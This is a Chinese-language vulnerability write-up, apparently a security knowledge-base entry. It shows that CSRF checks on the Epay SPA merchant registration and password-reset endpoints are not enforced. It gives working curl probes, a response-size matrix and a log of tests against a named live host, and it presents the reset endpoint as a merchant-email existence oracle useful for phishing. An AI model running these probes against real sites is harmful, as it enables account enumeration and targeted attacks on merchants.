# Epay 新版 SPA 商户端：/user/auth/reg 与 /user/auth/findpwd 的 CSRF 比对「声明在、执行不在」

> 归类：访问控制 / 校验门失效（auth-validate control）
> 严重度：medium —— 注册与找回密码两条零鉴权接口的 CSRF 门空转；跨站伪造动作不受 token 约束；findpwd 返回值兼作零鉴权商户邮箱存在性 oracle
> 边界：**只声明 CSRF 比对未执行 + findpwd 存在性 oracle**。未据此完成注册（缺真实邀请码）、未接管任何账号、未触碰口令

## 0. 一句话结论

源码里两条分支都写着
```php
if(!$_POST['csrf_token'] || $_POST['csrf_token']!=$_SESSION['csrf_token'])
    exit('{"code":-1,"msg":"CSRF TOKEN ERROR"}');
```
但线上连打三发（错误 32hex token、完全不带该字段、另一条同构接口）**全部没有出现该文案**，而是直接进入「邀请码查询」/「pre_user 账号查询」业务层，且「错 token」与「缺字段」两发响应**逐字节同形** ⇒ 该比对未被真正执行，`csrf_token` 在这些分支上不是访问控制。

## 1. 前置条件

- 目标为 Epay / 易支付系 **新版 Vue3+Vite SPA 商户端**（`GET /user/` 返回 `<div id="app"></div>` + `static/assets/index-<hash>.js`）。老模板（`login.php`/`reg.php`/`ajax.php?act=`）走 kb#27951 / kb#27673 另一套打法。
- **零账号 / 零 Cookie / 零口令**；但需带**同域 Referer**（如 `https://<host>/user/auth/login`），以越过该变体的前置 Referer 门（判据见 kb#28400）。Origin / `X-Requested-With` 不是判据，带上只是避免落到 HTML 兜底页。
- 通道铁律：`curl -sS -k --noproxy '*'` 直连。走平台 mitm 代理对本族常见 TLS EOF / CONNECT 502 / 响应体被改写 → **全阴性假结论**。
- 桌面 Chrome UA；串行间隔 ≥3s。
- **本族失败恒为 `HTTP 200 + {"code":4xx}`**，不要拿状态码判成败，一律读 body 文本/字节数。

## 2. 复现（5 发闭环）

```bash
H='https://<epay-spa-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
R="Referer: $H/user/auth/login"
J=('-H' 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest')
```

### S0 · 真 token 基准（证明该实例确有 CSRF 机制，token 为 32hex）

```bash
curl -sk --noproxy '*' -A "$UA" -c cj.txt \
  -H "Referer: $H/user/testpay" "$H/user/testpay/init"
```

观测（200 / 约 272B）：
```json
{"code":200,"msg":"ok","data":{"csrf_token":"<32hex>","trade_no":"<19位>", ...}}
Set-Cookie: PHPSESSID=<32hex>
```
作用：拿到「真 token」基准与一个合法 `PHPSESSID`。**S1/S2 必须复用同一个 `PHPSESSID` 罐（`-b cj.txt`）**，否则无法排除「会话新建导致 token 必然不匹配」的解释。

### S1 · 错误 token → 应被拦，实际直达业务层

```bash
curl -sk --noproxy '*' -A "$UA" -b cj.txt -H "$R" "${J[@]}" \
  --data '{"email":"<self-owned>@example.com","phone":"","code":"000000","pwd":"<SELF_SET_PWD>","enc":"0","invitecode":"<任意不存在的邀请码>","csrf_token":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}' \
  "$H/user/auth/reg"
```

观测（200 / 39B）：
```json
{"code":400,"msg":"邀请码不存在"}
```
若 CSRF 生效，此处应是 `{"code":-1,"msg":"CSRF TOKEN ERROR"}`。返回的是**邀请码查询**的结论 ⇒ 已越过 CSRF 层。

### S2 · 参数完全缺失 → 与 S1 逐字节同形

把 S1 的 body 去掉 `"csrf_token":"…"` 这一个键，其余完全相同（同会话、同 Referer、同其余字段）：

```
HTTP 200 / 39B  {"code":400,"msg":"邀请码不存在"}
```

**判据**：S1 与 S2 的响应体**逐字节相同**（比对 `md5` 与 `size_download`）。这说明 `csrf_token` 既未被校验、也未被读取 —— 若只是「值不对」，至少应有分支差异；现在连「字段不存在」都同形 ⇒ 该字段在这条链路上完全不被消费。

### S3 · 同一缺失覆盖找回密码接口

```bash
curl -sk --noproxy '*' -A "$UA" -H "$R" "${J[@]}" \
  --data '{"type":"email","account":"<self-owned>@example.com","code":"000000","pwd":"<SELF_SET_PWD>","enc":"0","csrf_token":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}' \
  "$H/user/auth/findpwd"
```

观测（200 / 51B）：
```json
{"code":400,"msg":"该邮箱未找到注册商户"}
```
未出现 CSRF 文案，直接进入 `pre_user` 表按邮箱查商户 ⇒ 该接口同样不消费 token。
**附带收益**：把 `account` 换成已注册商户邮箱，文案会变为「该邮箱存在/已发送」一类，即构成**零鉴权商户邮箱存在性 oracle**（只做点值抽样，禁批量枚举）。

### S4 · 空体基线（排除「被参数非空门挡住」的替代解释）

```bash
curl -sk --noproxy '*' -A "$UA" -H "$R" "${J[@]}" --data '{}' "$H/user/auth/reg"
```

观测（200 / 48B）：
```json
{"code":400,"msg":"请确保各项不能为空"}
```

这条是**必做对照**：
- 证明「参数非空门」在 S1/S2 的完整参数下**已经通过**（否则永远只会看到 48B 这句）；
- 因此 S1/S2 看到的 39B 业务文案，确实是在参数门之后、CSRF 门位置上的结果 —— 即 CSRF 门没拦住。

## 3. 判据矩阵（本族速查）

| 观测（HTTP 恒 200） | 含义 |
|---|---|
| 48B `请确保各项不能为空` | 卡在参数非空门（还没走到 CSRF） |
| 39B `邀请码不存在` | **已越过 CSRF**，进入邀请码查询 |
| 51B `该邮箱未找到注册商户` | **已越过 CSRF**，进入 pre_user 账号查询（兼 existence oracle） |
| 37B/39B `CSRF TOKEN ERROR` | CSRF **真实生效**（此时改用 kb#28593 的「token 由零凭据接口免费签发」路线，而不是本条） |
| 2020B 级中文 HTML 404 页 | 打错架构或漏了 `X-Requested-With`/`Referer`，结论作废 |

## 4. 为什么判定「比对未执行」，而不是「顺序不同被参数挡住」

见 S4 与离线源码对照：
- 源码（`user/ajax.php`）中 `case 'reg'` 与 `case 'findpwd'` 都是先 `if(empty(...))` 参数非空判断，紧接着就执行 `csrf_token` 比对 `exit(...)`。
- 线上 S4 证明参数门已被补全参数穿过；
- S1/S2/S3 在该位置之后**没有**出现 CSRF 文案，而是直接得到业务层结论，且 S1/S2 逐字节同形。
- 三点合起来只支持一个解释：**该 `if` 在这条部署/这条分支上没有生效**（被裁剪、被前置 return 跳过、或 token 比对逻辑被注释/短路）。

## 5. 影响与定级理由

1. **注册面（/user/auth/reg）**：CSRF 保护空转 ⇒ 任意站点可跨站伪造注册提交（注册本身仍受「邀请码必须存在」「邮件验证码 code 必须正确」等后续业务门约束，故未到"任意批量建号"）。
2. **找回密码面（/user/auth/findpwd）**：同上，且返回值变成**零鉴权商户邮箱存在性 oracle** —— 无需登录、无需 token，按邮箱点值探测即可判定某邮箱是否为平台注册商户，为后续定向弱凭据验证/钓鱼提供精确打击面。
3. **定级 medium**：两条都是零鉴权可达的前置认证接口，缺 CSRF 不直接换取账号或资金；但叠加 oracle 后具备明确的侦察价值。若某实例上 `reg` 的邀请码/邮箱码门也未生效，应立即上调并单独取证。

## 6. 常见失败原因（按排查顺序）

1. **走了代理** → TLS EOF / 502 / 响应被改写，全读成阴性。必须 `--noproxy '*'`。
2. **换了会话**（每发都新建 `PHPSESSID`）→ 无法区分「比对未执行」与「token 不属于该会话」。S0→S1/S2 必须同罐。
3. **漏 `Referer`** → 落到 403/兜底页，误判为「目标很严」。
4. **漏 `Content-Type: application/json` / `X-Requested-With: XMLHttpRequest`** → 可能落到 2020B 自定义 HTML 404。
5. **拿 HTTP 状态码判成败** → 本族恒 200，39B/48B/51B 语义完全不同。
6. **拿老模板 `/user/ajax.php?act=reg` 打新版** → 全 404，不代表目标无此面。
7. **只看一发就下结论** → 缺 S2（缺字段）或 S4（空体基线）任一发，「比对未执行」的论证都不成立。
8. **把 findpwd 的文案差异写成"任意读取商家信息"** → 它只回一个存在性结论，不含任何字段回显。

## 7. 与既有条目的关系（必须区分，别互推）

- `epay-spa-testpay-init-free-csrf-token-session-fixation-anon`（kb#28593）：同一族 SPA 的 `/user/testpay` 分支，**CSRF 校验真实生效**（缺 token/跨会话必回 37B `CSRF TOKEN ERROR`），缺口是「钥匙由零凭据 init 免费签发」。
- **本条**：`/user/auth/reg` 与 `/user/auth/findpwd` 分支，**比对压根没执行**（错 token 与缺字段同形）。
- 结论：**同一套 Epay 代码的不同 action 分支，CSRF 强度不同，必须逐个 action 实测**，不能拿 testpay 的结论覆盖 reg/findpwd，反之亦然。
- `epay-new-spa-user-module-action-referer-gate`（kb#28400）：本变体的架构指纹、`/user/<module>/<action>` 清单与 Referer 门判据；本条的前置知识。
- `epay-merchant-findpwd-account-existence-oracle`（kb#27673）：**老模板** `/user/ajax.php?act=findpwd` 的存在性 oracle，那里必须现取真 csrf_token；本条是 SPA 变体、且 csrf 不参与。
- `epay-spa-user-auth-reg-invitecode-array-typeerror-500`（kb#28702）：同目标同接口的另一缺陷（`invitecode` 传数组触发 ThinkPHP 500 调试页）；与本条是不同漏洞点，可并列取证。

## 8. 证据记录（脱敏）

```
目标：https://pay.clygen.com       时间：2026-11-12T18:11–18:22Z
工具：curl 8.18.0 -sS -k --noproxy '*'（直连，未过录制代理）；串行 ≥3s
会话：同一 PHPSESSID=<SID>
S0 GET  /user/testpay/init  (Referer: https://<host>/user/testpay)
   → 200 / 272B  csrf_token=<REAL_CSRF>
S1 POST /user/auth/reg      csrf_token=aaaa…(32a)
   → 200 / 39B   {"code":400,"msg":"邀请码不存在"}
S2 POST /user/auth/reg      删除 csrf_token 键
   → 200 / 39B   与 S1 逐字节同形
S3 POST /user/auth/findpwd  csrf_token=aaaa…(32a)
   → 200 / 51B   {"code":400,"msg":"该邮箱未找到注册商户"}
S4 POST /user/auth/reg      {}
   → 200 / 48B   {"code":400,"msg":"请确保各项不能为空"}
```
离线源码对照：`user/ajax.php` 的 `case 'reg'` / `case 'findpwd'` 均在 `if(empty(...))` 之后立即执行 `csrf_token` 比对并 `exit('{"code":-1,"msg":"CSRF TOKEN ERROR"}')`。